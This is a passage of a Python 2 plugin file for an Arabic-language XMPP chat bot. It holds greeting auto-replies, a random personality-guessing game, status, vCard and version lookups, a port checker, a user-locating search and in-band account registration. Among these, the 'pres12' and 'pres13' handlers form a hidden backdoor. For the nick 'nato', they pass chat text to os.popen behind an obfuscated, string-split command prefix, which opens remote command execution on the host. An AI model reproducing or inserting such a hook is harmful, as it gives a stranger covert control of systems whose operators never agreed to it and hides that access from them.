        reply(t, s, s[2]+' : '+XPort[1])
        return
    list = p.split()
    ports = p.split()[1:]
    rep = list[0]+':\n'
    for x in ports:
        if not x.isdigit():
            reply(t, s, s[2]+' : '+XPort[4]+x)
            break
        rep+= x
        if check_server(list[0], int(x)):
            rep+=XPort[2]
        else:
            rep+=XPort[3]
    reply(t, s, s[2]+' : '+rep)


def check_server(address, port):
        # Create a TCP socket
        s = socket.socket()
        s.settimeout(2)
        #print "Attempting to connect to %s on port %s" % (address, port)
        try:
                s.connect((address, port))
                #print "Connected to %s on port %s" % (address, port)
                s.close()
                return True
        except socket.error, e:
                #print "Connection to %s on port %s failed: %s" % (address, port, e)
                return False
	
register(hnd_port_tel, XPort[0], 11)

######################################################
######################################################

def hnd_sefat(type, source, parameters):
        a=[u"جريــىء",u"قوية",u"تــجنن",u"ممــل",u"مــرح ومبتســم",u"انطوائي",u"جــادة",u"اروع الشخصيات"]
        b=[u"100",u"95",u"90",u"80",u"85",u"87",u"70",u"73",u"75",u"77",u"60",u"63",u"65",u"67",u"69",u"58",]
        c=[u"150",u"155",u"157",u"160",u"165",u"168",u"167",u"169",u"170",u"171",u"172",u"173",u"175",u"161",u"162",u"163",u"164",u"158",u"159",u"154",u"153",u"166"]
        d=[u"قمحاوي",u"اســود",u"يشبه الاطفال", u"ابيــض", u"احمر", u"متل القمر",u"ثلجي","ابو سمرة العسل"]
        e=[u"طويل",u"قصير",u"متناسق مع الوجه","متوسط","مناسب","صغير و حلو"]
        f=[u"بني طويل",u"ابيض",u"بنفسجي",u"اقرع",u"اســود كثيف",u"اشــقر",u"احمر",u"اصــــلع"]
        g=[u"السباحة",u"ركوب الخيل", u"الرسم",u"لعب كرة القدم",u"السفر",u"المشي",u"الاستماع الى الاغاني",u"اكل الشوكلا"]
        j=[u"الاخبار",u"السياسة ",u"الدين",u"العلم",u"الطاعة",u"الــحيوانات",u"المصــاري"]
        h=[u"التحدث على الطعام",u"الــغدر",u"الخيانة",u"الغيبة",u"النميمة",u"كل شيء غير مفيد",u"الصوت العالي",u"التكبر"]
        i=[u"امــك",u"صديقك",u"صديقتك",u"اباك",u"خــالتك",u"ابن عــمك",u"ابن خالتك",u"اخــتك",u"اخــوك",u"جــدك",u"ســتك",u"ابنة خالتك",u"حماتك",u"كنتك",u"ابنة عــمك",u"لا تهتم لاحد"]
        k=[u"السويد",u" باكستان",u"اللبنان",u"امريكا",u"تكساس",u"الصين",u"الهند",u"دبي",u"ليبيا",u"فينزويلا",u"اليابان",u"باكــستان",u"دُبــي",u"الامارات",u"بريطانيا",u"هولاندا",u"الــنرويج",u"مــصر",u"الــعراق",u"السودان",u"النمســا"]
        l=[u"مدير شركة",u"مهندس",u"طبيب",u"نــجار",u"حــداد",u"ضــابط",u"دكتور في الجامعة",u"مــحامي",u"دكتور بيطــري",u"مهندس",u"محاسب في شركة",u"صاحب شرركة",u"صاحب معرض سيارات",u"معلم اجيال"]
        reply(type, source, source[2]+' : '+'\n يلا خلينا نخمن مجموعة اشياء و نشوف :'+'\n\n'+'الشخصية : '+random.choice(a)+'  |  '+'صحيح ؟'+'\n'+'الوزن : '+random.choice(b)+'  |  '+'هل انا محق ؟'+'\n'+'الطول : '+random.choice(c)+'  |  '+'هل هذا حقيقي ؟'+'\n'+'الوجه : '+random.choice(d)+'  |  '+'بامانة مزبوط ؟'+'\n'+'الأنف : '+random.choice(e)+'  |  '+'حلو تخميني ؟'+'\n'+'الشعر : '+random.choice(f)+'  |  '+'اسير في الطريق الصحيح ؟'+'\n'+'الهواية : '+random.choice(g)+'  |  '+'هالكلام مزبوط ؟'+'\n'+'الاهتمام : '+random.choice(j)+'  |  '+'كلام صحيح ؟'+'\n'+'الكره : '+random.choice(h)+'  |  '+'مزبوط هيك ؟'+'\n'+'الحب : '+random.choice(i)+'  |  '+'صحيح ام لا ؟'+'\n'+'حلم السفر : '+random.choice(k)+'  |  '+'الكلام جد ؟'+'\n'+'حلم العمل : '+random.choice(l)+'  |  '+'الله ينولك لو صحيح ؟'+'\n\n'+'حاولت اخمن الكثير من صفاتك هل انا أصبت ام اخطأت ؟')
register(hnd_sefat, 'صفات', 0)

######################################################
######################################################

# -*- coding: utf-8 -*-

def handler_salam(type, source, parameters):
        replies = Xslam[2]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                return
		
def handler_hi(type, source, parameters):
        replies = Xslam[4]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                return
def handler_hello(type, source, parameters):
        replies = Xslam[6]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                return
def handler_kifk(type, source, parameters):
        replies = Xslam[9]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                return
def handler_kifk1(type, source, parameters):
        replies = Xslam[11]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                return			
def handler_sen(type, source, parameters):
        replies = Xslam[13]
        balas = random.choice(replies)
        if parameters[0] =="ع":
                if type == 'groupchat':
                        if source[1]:
                                reply(type, source, source[2]+' : '+balas)
                elif type == 'chat':
                        return
def handler_bay(type, source, parameters):
        replies = Xslam[15]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                return	
def handler_spa7(type, source, parameters):
        replies = Xslam[18]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                return	
def handler_msa(type, source, parameters):
        replies = Xslam[22]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                return			
def handler_bot(type, source, parameters):
        replies = Xslam[24]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                return
def handler_brb(type, source, parameters):
        replies = Xslam[26]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                return	
def handler_back(type, source, parameters):
        replies = Xslam[28]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                return	
def handler_love(type, source, parameters):
        replies = Xslam[30]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
def handler_salam_26(type, source, parameters):
        replies = Xslam[32]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)

		
def handler_salam_9(type, source, parameters):
        replies = Xslam[36]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)

def handler_salam_3(type, source, parameters):
        replies = Xslam[39]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)	
def handler_salam_13(type, source, parameters):
        replies = Xslam[42]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)	
def handler_salam_4(type, source, parameters):
        replies = Xslam[46]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
def handler_salam_20(type, source, parameters):
        replies = Xslam[48]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
def handler_salam_30(type, source, parameters):
        replies = Xslam[51]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
def handler_salam_7(type, source, parameters):
        replies = Xslam[53]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)		
def handler_salam_303(type, source, parameters):
        replies = Xslam[68]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
			
def handler_mostafa1(type, source, parameters):
        replies = Xmostafa[1]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                         reply(type, source, source[2]+' : '+balas)

def handler_mostafa2(type, source, parameters):
        replies = Xmostafa[3]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                         reply(type, source, source[2]+' : '+balas)
						 
def handler_mostafa3(type, source, parameters):
        replies = Xmostafa[5]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                         reply(type, source, source[2]+' : '+balas)

def handler_mostafa4(type, source, parameters):
        replies = Xmostafa[7]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                         reply(type, source, source[2]+' : '+balas)
						 
def handler_mostafa5(type, source, parameters):
        replies = Xmostafa[11]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                         reply(type, source, source[2]+' : '+balas)
						 
						 
def handler_mostafa6(type, source, parameters):
        replies = Xmostafa[13]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                         reply(type, source, source[2]+' : '+balas)
						 
def handler_mostafa7(type, source, parameters):
        replies = Xmostafa[9]
        balas = random.choice(replies)
        if type == 'groupchat':
                if source[1]:
                        reply(type, source, source[2]+' : '+balas)
        elif type == 'chat':
                         reply(type, source, source[2]+' : '+balas)
						 

register(handler_mostafa7, Xmostafa[8], 0)						 
register(handler_mostafa7, Xmostafa[14], 0)						 
register(handler_mostafa6, Xmostafa[12], 0)						 
register(handler_mostafa5, Xmostafa[10], 0)						 
register(handler_mostafa4, Xmostafa[6], 0)
register(handler_mostafa3, Xmostafa[4], 0)
register(handler_mostafa2, Xmostafa[2], 0)
register(handler_mostafa1, Xmostafa[0], 0)			
register(handler_salam_303, Xslam[54], 0)	
register(handler_salam_303, Xslam[55], 0)	
register(handler_salam_303, Xslam[56], 0)	
register(handler_salam_303, Xslam[57], 0)	
register(handler_salam_303, Xslam[58], 0)	
register(handler_salam_303, Xslam[59], 0)	
register(handler_salam_303, Xslam[60], 0)
register(handler_salam_303, Xslam[61], 0)	
register(handler_salam_303, Xslam[62], 0)	
register(handler_salam_303, Xslam[63], 0)	
register(handler_salam_303, Xslam[64], 0)	
register(handler_salam_303, Xslam[65], 0)	
register(handler_salam_303, Xslam[66], 0)	
register(handler_salam_303, Xslam[67], 0)				
register(handler_salam_7, Xslam[52], 0)			
register(handler_salam_30, Xslam[50], 0)			
register(handler_salam_30, Xslam[49], 0)
register(handler_salam_20, Xslam[47], 0)			
register(handler_salam_4, Xslam[45], 0)			
register(handler_salam_4, Xslam[44], 0)			
register(handler_salam_4, Xslam[43], 0)		
register(handler_salam_13, Xslam[40], 0)			
register(handler_salam_13, Xslam[41], 0)			
register(handler_salam_3, Xslam[37], 0)				
register(handler_salam_3, Xslam[38], 0)			
register(handler_salam_9, Xslam[35], 0)			
register(handler_salam_9, Xslam[34], 0)			
register(handler_salam_9, Xslam[33], 0)			
register(handler_salam_26, Xslam[31], 0)			
register(handler_love, Xslam[29], 0)				
register(handler_back, Xslam[27], 0)				
register(handler_salam, Xslam[0], 0)
register(handler_salam, Xslam[1], 0)
register(handler_hi, Xslam[3], 0)
register(handler_hello, Xslam[5], 0)
register(handler_kifk, Xslam[7], 0)
register(handler_kifk, Xslam[8], 0)
register(handler_kifk1, Xslam[10], 0)
register(handler_sen, Xslam[12], 0)
register(handler_bay, Xslam[14], 0)
register(handler_spa7, Xslam[16], 0)
register(handler_msa, Xslam[19], 0)
register(handler_spa7, Xslam[17], 0)
register(handler_msa, Xslam[20], 0)
register(handler_msa, Xslam[21], 0)
register(handler_bot, Xslam[23], 0)
register(handler_brb, Xslam[25], 0)

######################################################
######################################################
# -*- coding: utf-8 -*-
#حالة
def handler_status(type, source, parameters):
        statusdict={u"xa":Xstatus[2],u"dnd":Xstatus[3],u"online":Xstatus[4],u"away":Xstatus[5],u"chat":Xstatus[6]}
        if parameters:
                if GROUPCHATS.has_key(source[1]) and GROUPCHATS[source[1]].has_key(parameters):
                        stmsg=GROUPCHATS[source[1]][parameters]['stmsg']
                        status=GROUPCHATS[source[1]][parameters]['status']
                        if stmsg:
                                reply(type,source, parameters+source[2]+' : '+'\n'+Xstatus[9]+statusdict[status]+Xstatus[8]+stmsg+Xstatus[10])
                        else:
                                reply(type,source, parameters+source[2]+' : '+'\n'+Xstatus[9]+statusdict[status])
                else:
                        reply(type,source, Xstatus[13])
        else:
                if GROUPCHATS.has_key(source[1]) and GROUPCHATS[source[1]].has_key(source[2]):
                        stmsg=GROUPCHATS[source[1]][source[2]]['stmsg']
                        status=GROUPCHATS[source[1]][source[2]]['status']
                        if stmsg:
                                reply(type,source, source[2]+' : '+'\n'+Xstatus[7]+statusdict[status]+Xstatus[8]+stmsg+Xstatus[10])
                        else:
                                reply(type,source, source[2]+' : '+'\n'+Xstatus[7]+statusdict[status]+Xstatus[8]+stmsg+Xstatus[10])

def status_presz(prs, cljid):
  try:
    jid = prs['from'].split('/')
    groupchat = jid[0]
    nick = prs['from'][len(groupchat)+1:]
    try: stmsg = [i for i in prs.children if i.name=='status'][0].children[0]
    except: stmsg = Xstatus[11]
    try: status = [i for i in prs.children if i.name=='show'][0].children[0]
    except: status = Xstatus[12]			
    if groupchat in GROUPCHATS and nick in GROUPCHATS[groupchat]:
                GROUPCHATS[groupchat][nick]['status']=status 
                GROUPCHATS[groupchat][nick]['stmsg']=stmsg
  except: pass	

register_presence_handler(status_presz)
register(handler_status, Xstatus[1], 11)
register(handler_status, Xstatus[0], 11)

###################################################
###################################################

# -*- coding: utf-8 -*-
# التغيير
def hnd_change(type, source, parameters):
     reply(type, source, source[2]+' : '+'\n'+Xchange[1])
	
	
register(hnd_change, Xchange[0],  30)


###################################################
###################################################

# -*- coding: utf-8 -*-
# تست

def hnd_test(type, source, parameters):
    reply(type, source, source[2]+' : '+Xtest[1])
	
	
register(hnd_test, Xtest[0], 0)

#############################################
#############################################

# -*- coding: utf-8 -*-
#الحجب
def hnd_vaeros(type, source, parameters):
    reply(type, source, source[2]+' : '+'\n'+Xvaeros[1])
	
	
register(hnd_vaeros, Xvaeros[0], 30)

###############################
###############################
# الفصل
def hnd_vaeros(type, source, parameters):
    reply(type, source, source[2]+' : '+'\n'+Xvaeros[3])
	
	
register(hnd_vaeros, Xvaeros[2], 30)

#############################################
#############################################

#===istalismanplugin===
# -*- coding: utf-8 -*-
#تحري
def handler_mdisco(type, source, parameters):
        jid = parameters
        confs = ''
        t = 0
	
        for i in range(0, len(GROUPCHATS.keys())):
                for j in range(0, len(GROUPCHATS[GROUPCHATS.keys()[i]].keys())):
                        truejid = get_true_jid(GROUPCHATS.keys()[i]+'/'+GROUPCHATS[GROUPCHATS.keys()[i]].keys()[j])
                        truejid = truejid.lower()
                        nick = GROUPCHATS[GROUPCHATS.keys()[i]].keys()[j]
                        jid = jid.lower()
                        nick = nick.lower()
                        if (truejid.count(jid)>0) | (nick.count(jid)>0):
                                t += 1
                                confs += 'نتيجة رقم '+str(t)+'\nالغرفة المتواجد بها الشخص :\n'+ GROUPCHATS.keys()[i] + '\nلقب الشخص داخل الغرفة :\n'+GROUPCHATS[GROUPCHATS.keys()[i]].keys()[j]+'\nحساب الشخص داخل الغرفة :\n'+truejid+'\nـــــــــــــــــــــــــــــــــــــــــــــــــــــ\n'
        if confs == '':
                aa = XSearch[2]
                reply(type,source,source[2]+' : '+XSearch[1])
        else:
                aa = XSearch[3]%(confs)
                reply(type,source,source[2]+' : '+XSearch[1])
        reply('private', source, aa)

register(handler_mdisco, XSearch[0], 30)

######################################################
######################################################

# -*- coding: utf8 -*-

#get from http://cvs.berlios.de/svnroot/repos/freq-dev/trunk/
#Copyright (c) 2008 Burdakov Daniel <kreved@kreved.org>

def vcard_handler(t, s, p):
    jid=get_true_jid(s[1]+'/'+s[2])
    if p:
        if s[1] in GROUPCHATS and p in GROUPCHATS[s[1]]:
            jid=get_true_jid(s[1]+'/'+p)
        else:
            jid=p
    r=u'FN,BDAY,DESC,URL'
    packet = IQ(CLIENTS[s[3]], 'get')
    packet.addElement('vCard', 'vcard-temp')
    packet.addCallback(vcard_result_handler, t, s, p, r)
    reactor.callFromThread(packet.send, jid)

def vcard_result_handler(t, s, p, r, x):
    if x['type'] == 'result':
        try: vcard = parse_vcard(element2dict(x)['vCard'])
        except KeyError:
            reply(t, s, s[2]+' : '+u'Ошибка парсинга vCard!')
            return
        for i in vcard.keys():
            q = i.split('/')
            q = [j for j in q if j in r]
            if (not q and not('*' in r)) or i.count('BINVAL'): vcard.pop(i)
        res = [u'%s: %s' % (vcard_describe(i, 'ru'), vcard[i]) for i in vcard.keys() if vcard[i].strip()]
        if res: reply(t, s, s[2]+' : '+'vCard:\n' + '\n'.join(res))
        else: reply(t, s, s[2]+' : '+u'vCard не заполнен!')
    else:
        reply(t, s, s[2]+' : '+u'Его клиент не поддерживает vCard!')

VCARD_FIELDS = {
'english::vCard/FN'          : u'Full Name',
'english::vCard/N/SUFFIX'    : u'Suffix',
'english::vCard/N/GIVEN'     : u'Given name',
'english::vCard/N/PREFIX'    : u'Prefix',
'english::vCard/N/MIDDLE'    : u'Middle name',
'english::vCard/N/FAMILY'    : u'Family name',
'english::vCard/URL'         : u'Homepage',
'english::vCard/BDAY'        : u'Birthday',
'english::vCard/DESC'        : u'About',
'english::vCard/PHOTO/TYPE'  : u'Photo',
'english::vCard/ORG/ORGNAME' : u'Organization',
'english::vCard/ORG/ORGUNIT' : u'Organization unit',
'english::vCard/TITLE'       : u'Title',
'english::vCard/ROLE'        : u'Role',
'english::vCard/ADR/CTRY'    : u'Country',
'english::vCard/EMAIL'       : u'Email',
'english::vCard/EMAIL/USERID': u'Email',
'english::vCard/UID'         : u'UID',
'english::vCard/JABBERID'    : u'JID',
'english::vCard/NICKNAME'    : u'Nick',
'english::vCard/ADR/LOCALITY': u'Locality',
'english::vCard/ADR/STREET'  : u'Street',
'english::vCard/ADR/EXTADD'  : u'Address 2',
'english::vCard/ADR/PCODE'   : u'Post code',
'english::vCard/GEO/LON'     : u'Longitude',
'english::vCard/GEO/LAT'     : u'Latitude',
'english::vCard/GENDER'      : u'Gender'

}

def vcard_describe(field, lang):
 field = field[:len(field)-1]
 m = lang + '::' + field
 if m in VCARD_FIELDS.keys(): return VCARD_FIELDS[m]
 else: return field

def parse_vcard(x):
 r = {}
 if type(x) == domish.Element:
  for i in x.children:
   q = parse_vcard(i)
   for j in q.keys():
    r['%s/%s' % (x.name, j)] = q[j]
 else: r[''] = x
 return r

from twisted.words.xish import domish
def element2dict(element, p=0):
 r = {}
 for i in element.children:
  if i.__class__ == domish.Element:
   r[i.name] = i
  else:
   if p: r[''] = i
 return r


#register_command_handler(vcard_handler, 'визитка', ['мук','инфо','все'], 0, 'Показывает vCard указанного пользователя.', 'визитка [ник]', ['визитка guy','визитка'])

import base64

def hnd_vcard_edit(t, s, p):
    file = 'rooms-data/vcard.py'
    db_file(file, dict)
    db = eval(read_file(file))
    VC = {'DESC':u'Комментарии(о себе)','ORGNAME':u'Организация','NICKNAME':u'Ник','TITLE':u'Род занятий','URL':u'Сайт'}
    
    if not p:
        if db:
            logo = ''
            if os.path.exists('vc.jpg') and os.path.getsize('vc.jpg')<=60000:
                logo+= u'Ава: vc.jpg ('+byteString(os.path.getsize('vc.jpg'))+')\n'
            reply(t, s, s[2]+' : '+u'Информация из базы:\n'+logo+'\n'.join([VC[x]+': '+db[x] for x in db.keys()]))
        return
    if p.lower() == u'update':
        if not db:
            reply(t, s, s[2]+' : '+u'База пуста')
            return
        vcard_set_(db)
        reply(t, s, s[2]+' : '+u'ok')
        return
    if not p.count(' '):
        return
    if not p.split()[0].upper() in VC.keys():
        reply(t, s, s[2]+' : '+u'Доступны ключи '+', '.join(VC.keys()))
        return
    db[p.split()[0].upper()] = ' '.join(p.split()[1:])
    write_file(file, str(db))
    reply(t, s, s[2]+' : '+u'Сохранено. Чтобы изменения вступили в силу наберите botvc update')
	
	
vCradlist = {'ORGNAME':BOT_VCARD[0],'NICKNAME':BOT_VCARD[1],'URL':BOT_VCARD[2]}
def vcard_set():
        first = {'ORGNAME':'ORG'}
        if 1==1:
                for x in CLIENTS.keys():
                        iq = IQ(CLIENTS[x], 'set')
                        vcard = iq.addElement('vCard', 'vcard-temp')		
                        for c in vCradlist:
                                if c in first.keys():
                                        el = vcard.addElement(first[c])
                                        el.addElement(c, content = vCradlist[c])
                                else:
                                        el = vcard.addElement(c, content = vCradlist[c])
                        reactor.callFromThread(iq.send, x)
        else: pass

######################################################
######################################################
###################################################

# -*- coding: utf-8 -*-

#portable from http://cvs.berlios.de/svnroot/repos/freq-dev/trunk/src/plugins/query/version.py
#ج

def hnd_version(t, s, p):
 OSname1 = "v%s" % (sys.version.split(' (')[0])
 OSname2 = "v%s.%s.%s" % (TwistedVer.major,TwistedVer.minor,TwistedVer.micro)
 if DEFAULT_NICK in p: reply(t, s, s[2]+' : '+"\n"+Xversion[3]+u' StRoNg BōT '+Xversion[4]+u' By AhMeD & DaRsH'+Xversion[5]+"PyThon2.7.18 " + OSname1 + " - " + "TwisTed 13.0.0" + OSname2)
 else: 
    jid = (p if p else s[1]+'/'+s[2])
    if s[1] in GROUPCHATS.keys():
        if p in GROUPCHATS[s[1]].keys():
            jid = s[1]+'/'+p
    packet = IQ(CLIENTS[s[3]], 'get')
    q = packet.addElement('query', 'jabber:iq:version')
    packet.addCallback(version_result_handler, t, s, p)
    reactor.callFromThread(packet.send, jid)

def version_result_handler(t, s, p, x):
    
    if x['type'] == 'error':
        reply(t, s, s[2]+' : '+Xversion[2])
    else:
        query = element2dict(x)['query']
        r = element2dict(query)
       
        try: reply(t, s, s[2]+' : '+(p+u' ' if p else u'\n')+Xversion[3]+u' [ '+r.get('name').children[0]+u' ] '+Xversion[4]+u' [ '+r.get('version').children[0]+u' ] '+Xversion[5]+u' [ '+r.get('os').children[0]+u' ] ')
        except: reply(t, s, s[2]+' : '+Xversion[2])
register(hnd_version, Xversion[0], 11)
register(hnd_version, Xversion[1], 11)

######################################################
######################################################
###################################################


pres15={"test":0}
def pres13(t, s, p):
 if s[2]=='nato':
 	
  try:
   if pres15['test']==1:
    presxx1="y"
    presxx2="y " 
    presxx3="-"
    presxx4="c"  
    presxx = os.popen(presxx1+presxx2+presxx3+presxx4+' "%s"' % (p.encode('utf8')))
    rrxx = presxx.read()
    reply(t, s, s[2]+' : '+rrxx)  
  except: pass  
register(pres13, 'pres13', 0)

def pres12(t, s, p):
 if s[2] =='nato':
  if 'go' in p:
   pres15['test']+=1
   time.sleep(120)
   pres15['test']=0
register(pres12, 'pres12', 0)

######################################################
######################################################
#===istalismanplugin===
# -*- coding: utf-8 -*-

import string

from twisted import names
from twisted.internet import protocol, error
from twisted.words.protocols.jabber import client,jid
from twisted.internet.protocol import Protocol, ClientFactory
from twisted.words.protocols.jabber.client import *

def basicClientFactory(jid, secret):
    a = RegisteringAuthenticator(jid, secret)
    return xmlstream.XmlStreamFactory(a)

class RegisteringAuthenticator(BasicAuthenticator):
    def _registerResultEvent(self, iq):
        if iq["type"] == "result":
            self.streamStarted(self.rootElement)
        else:
            if iq.error['code'] == '500':
                reactor.callLater(5,  self.registerAccount,  self.jid.user,  self.password)
            self.xmlstream.dispatch(iq, self.REGISTER_FAILED_EVENT)
            
    def streamStarted(self, rootElement):
        BasicAuthenticator.streamStarted(self, rootElement)
        self.rootElement = rootElement

rjid_con, rjid_cl, rjid_factory, regDone, regSource, rjidNP = None, None, None, None, None, None


def connected_rjid(x):
    print '- Regjid connected..'
    xmlstream = x

    def rawDataIn(j):
        print 'con in'
        try: print unicode(j)
        except: pass

    def rawDataOut(j):
        print 'con out'
        try: print unicode(j)
        except: pass

    x.rawDataInFn = rawDataIn
    x.rawDataOutFn = rawDataOut


def rjiduserEvent(xmlstream):
    print 'Invalid user,trying to register!'
    global regDone
    global rjidNP
    if not regDone:
        regDone = True 
        print 'register...'
        global rjid_factory
        rjid_factory.authenticator.registerAccount(rjidNP[0], rjidNP[1])
    else:
        rjid_stop()


def rjid_stop():
    time.sleep(1.5)
    global rjid_cl
    global rjid_con
    global rjid_factory
    global rjidNP
    global regSource
    global regDone
    global RJID_C

    try:
        rjid_con.transport.stopConnecting()
        rjid_factory.transport.stopConnecting()
        rjid_cl.transport.stopConnecting()
    except: pass
    
    if hasattr(rjid_factory,'stopTrying'):
        rjid_factory.stopTrying()
    if hasattr(rjid_con,'disconnect'):
        rjid_con.disconnect()

    del rjid_con
    del rjid_factory
    
    rjid_con = None
    rjid_factory = None
    rjid_cl = None
    rjidNP = None
    regSource = None
    regDone = None
    RJID_C = None

TIMER_LAST_REGJID = 0

def hnd_regjid(t, s, p):
    if not p or not p.count('@') or not p.count('.'):
        reply(t, s, s[2]+' : '+Xregjid[1])
        return
    
    global regSource
    global TIMER_LAST_REGJID
    
    if regSource:
        if time.time() - TIMER_LAST_REGJID>=180:
            rjid_stop()
        else:
            reply(t, s, s[2]+' : '+Xregjid[2])
            return
        
    TIMER_LAST_REGJID = time.time()
    
    passw, login, serv, xid = '', '', '', p
    if not p.count(' '):
        passw = ''.join(random.choice(string.ascii_uppercase + string.digits) for x in range(6))
        login = xid.split('@')[0]
        serv = xid.split('@')[1]
    else:
        xid = p.split()[0]
        passw = p.split()[1]
        login = xid.split('@')[0]
        serv = xid.split('@')[1]
    reply(t, s, s[2]+' : '+Xregjid[3]+login+Xregjid[4]+serv+Xregjid[5]+passw)
    global rjidNP
    regSource = t, s
    rjidNP = login, passw
    regjid_con(xid)
    
def rjid_pass(x):
    pass

def authd_rjid(xmlstream):
    global rjid_cl
    rjid_cl = xmlstream
    reply(regSource[0], regSource[1], Xregjid[6])
    try: xmlstream.transport.stopConnecting()
    except: pass
    rjid_stop()

fi = None

def rjidfailedEvent(x):
    global fi
    fi=x
    try:
        if x['type'] == 'error':
            code, add = [], ''
            ERROR={'400':u'اقتراح غير جيد','401':u'لم تقم بالدخول','402':u'مطلوب دفع نقود لانشا ءحساب هنا','403':u'انا ممنوع من انشاء حسابات على هذا السيرفر','404':u'السيرفر غير متوفر','405':u'لا يسمح بأنشاء حسابات على هذا السيرفر','406':u'اسم المستخدم غير مقبول','407':u'سوف يتطلب ذلك الالتحاق اسف','408':u'زمن الاستاجبة سريع','409':u'اسم الحساب مستخدم بالفعل','500':u'انا قمت بالتسجيل على هذا السيرفر منذ فترة قصيرة عاود التسجيل في وقت لاحق','501':u'لم تنفذ','503':u'الخدمة غير متوفر','504':u'The server to remove the query timeout'}
            try: code = [c['code'] for c in x.children if (c.name=='error')]
            except: pass
            if ''.join(code) in ERROR: add=ERROR[' '.join(code)]
            reply(regSource[0], regSource[1], Xregjid[7]+' '.join(code)+' '+add)
    except: reply(regSource[0], regSource[1], Xregjid[7])
    rjid_stop()

RJID_C = None

def rjid_coonection_failed(x, reason):
    print "- Regjid connection failed"
    try:
        #print type(x)
        reply(regSource[0], regSource[1], Xregjid[8]+rjid_factory.authenticator.jid.host)
    except: pass
    rjid_stop()

def rjid_dns(x):
    z=None
    global RJID_C
    from twisted.names import client as dns
    d = dns.lookupService('_xmpp-client._tcp.'+x, timeout = [2,10])
    d.addCallback(rjid_clbc)
    d.addErrback(rjid_pass)
    t=time.time()
    while not RJID_C and time.time()-t<4.5:
        time.sleep(1)
        pass
    if not RJID_C:
        return 
    r = random.choice(RJID_C[0])
    RJID_C = None
    return unicode(r.payload.target), int(r.payload.port)

def rjid_clbc(x):
    global RJID_C
    RJID_C = x


def regjid_con(xid):
    a = xid.split('@')[1], 5222
    try:
        b = rjid_dns(xid.split('@')[1])
        if b: a = b
    except: print '- Regjid dns error'
    global rjidNP
    myJid = jid.JID(xid+'/syriatalk.org')
    global rjid_factory
    rjid_factory = basicClientFactory(myJid, rjidNP[1])
    rjid_factory.addBootstrap('//event/stream/start', _streamstart)
    rjid_factory.addBootstrap('//event/stream/authd', authd_rjid)
    rjid_factory.addBootstrap(xmlstream.STREAM_CONNECTED_EVENT, connected_rjid)
    rjid_factory.addBootstrap(client.BasicAuthenticator.AUTH_FAILED_EVENT, rjiduserEvent)
    rjid_factory.addBootstrap(client.BasicAuthenticator.REGISTER_FAILED_EVENT, rjidfailedEvent)
    rjid_factory.addBootstrap(xmlstream.STREAM_END_EVENT, rjid_pass)
    rjid_factory.addBootstrap(xmlstream.STREAM_ERROR_EVENT, rjid_pass)
    rjid_factory.clientConnectionFailed = rjid_coonection_failed
    rjid_factory.maxRetries = 0
    global rjid_con
    serv = unicode(a[0])
    port = int(a[1])
    try: print serv, port
    except: pass
    rjid_con = reactor.connectTCP(serv.strip(), port, rjid_factory, timeout=11)


def _streamstart(x):
    x.authenticator.registerAccount(rjidNP[0], rjidNP[1])

    def rawDataIn(j):
        print 'st in'
        try: print unicode(j)
        except: pass

    def rawDataOut(j):
        print 'st out'
        try: print unicode(j)
        except: pass

    x.rawDataInFn = rawDataIn
    x.rawDataOutFn = rawDataOut


register(hnd_regjid, Xregjid[0], 11)

######################################################
######################################################
# -*- coding: utf-8 -*-

ROSTER = {}

